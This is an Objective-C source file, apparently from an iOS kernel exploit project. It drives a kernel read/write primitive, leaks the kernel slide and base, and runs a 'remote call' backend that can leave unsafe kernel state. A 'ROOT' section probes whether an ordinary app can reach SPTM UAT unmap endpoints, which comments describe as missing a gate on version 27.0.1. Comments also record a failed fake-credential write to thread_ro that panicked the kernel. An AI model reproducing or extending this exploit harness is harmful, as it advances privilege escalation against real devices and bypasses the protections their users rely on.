#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>
#include <sys/sysctl.h>
#import <Metal/Metal.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (UAT unmap endpoint reachability probe)

// History: the ANE max-store attempt against thread_ro (an SPTM read-only
// page) panicked at 20:51 on 2027-01-01 with a kernel data abort in
// AppleH11ANEInterface writing the threads_ro page (far 0xffffffe059fb94b8,
// x8/x9 = scratch fake cred). ANE DMA cannot reach SPTM read-only pages, so
// that route is closed.
//
// Current route (UAT_GATE_2701.md): on 27.0.1 the four SPTM UAT endpoints
// (REMOVE_CTX_ID / UNMAP_CONTINUE / PREPARE_FW_UNMAP_CONTINUE / UNMAP_TABLE)
// lack the Dekker gate that 27.2 adds. This probe only checks whether the
// unmap endpoints are reachable from an ordinary app: it reads the
// kern.sptm.event_counters.UAT_UNMAP_* sysctls, allocates and frees Metal
// buffers (GPU pages go through IOUAT map/unmap), and reports the deltas.
// It performs no kernel writes.

static uint64_t RootReadCounter(const char* name) {
    uint64_t value = 0;
    size_t size = sizeof(value);
    if (sysctlbyname(name, &value, &size, NULL, 0) != 0) return ~0ULL;
    return value;
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: UAT unmap endpoint probe");
      const char* kMarked = "kern.sptm.event_counters.UAT_UNMAP_MARKED";
      const char* kProcessed = "kern.sptm.event_counters.UAT_UNMAP_PROCESSED";
      const char* kUnmarked = "kern.sptm.event_counters.UAT_UNMAP_UNMARKED";
      uint64_t m0 = RootReadCounter(kMarked), p0 = RootReadCounter(kProcessed), u0 = RootReadCounter(kUnmarked);
      emit([NSString stringWithFormat:@"before marked=%llu processed=%llu unmarked=%llu", m0, p0, u0]);

      id<MTLDevice> device = MTLCreateSystemDefaultDevice();
      emit([NSString stringWithFormat:@"metal device=%@", device ? device.name : @"(nil)"]);
      if (!device) {
          emit(@"Metal device unavailable");
          finish(NO);
          return;
      }
      const NSUInteger count = 64, length = 1 << 16;
      NSMutableArray* buffers = [NSMutableArray arrayWithCapacity:count];
      for (NSUInteger i = 0; i < count; ++i) {
          id<MTLBuffer> buffer = [device newBufferWithLength:length options:MTLResourceStorageModeShared];
          if (buffer) [buffers addObject:buffer];
      }
      emit([NSString stringWithFormat:@"allocated %lu buffers (%lu bytes each)", (unsigned long)buffers.count, (unsigned long)length]);
      uint64_t m1 = RootReadCounter(kMarked), p1 = RootReadCounter(kProcessed), u1 = RootReadCounter(kUnmarked);
      emit([NSString stringWithFormat:@"after alloc marked=%llu processed=%llu unmarked=%llu", m1, p1, u1]);

      [buffers removeAllObjects];
      buffers = nil;
      usleep(800 * 1000);
      uint64_t m2 = RootReadCounter(kMarked), p2 = RootReadCounter(kProcessed), u2 = RootReadCounter(kUnmarked);
      emit([NSString stringWithFormat:@"after free marked=%llu processed=%llu unmarked=%llu", m2, p2, u2]);

      BOOL readable = (m0 != ~0ULL) || (p0 != ~0ULL) || (u0 != ~0ULL);
      BOOL changed = (m1 != m0) || (p1 != p0) || (u1 != u0) || (m2 != m0) || (p2 != p0) || (u2 != u0);
      if (!readable) {
          emit(@"UAT event counters not readable via sysctl");
      } else if (changed) {
          emit(@"UAT unmap endpoints reachable from this process");
      } else {
          emit(@"UAT counters readable but unchanged by Metal alloc/free");
      }
      finish(changed);
    });
}
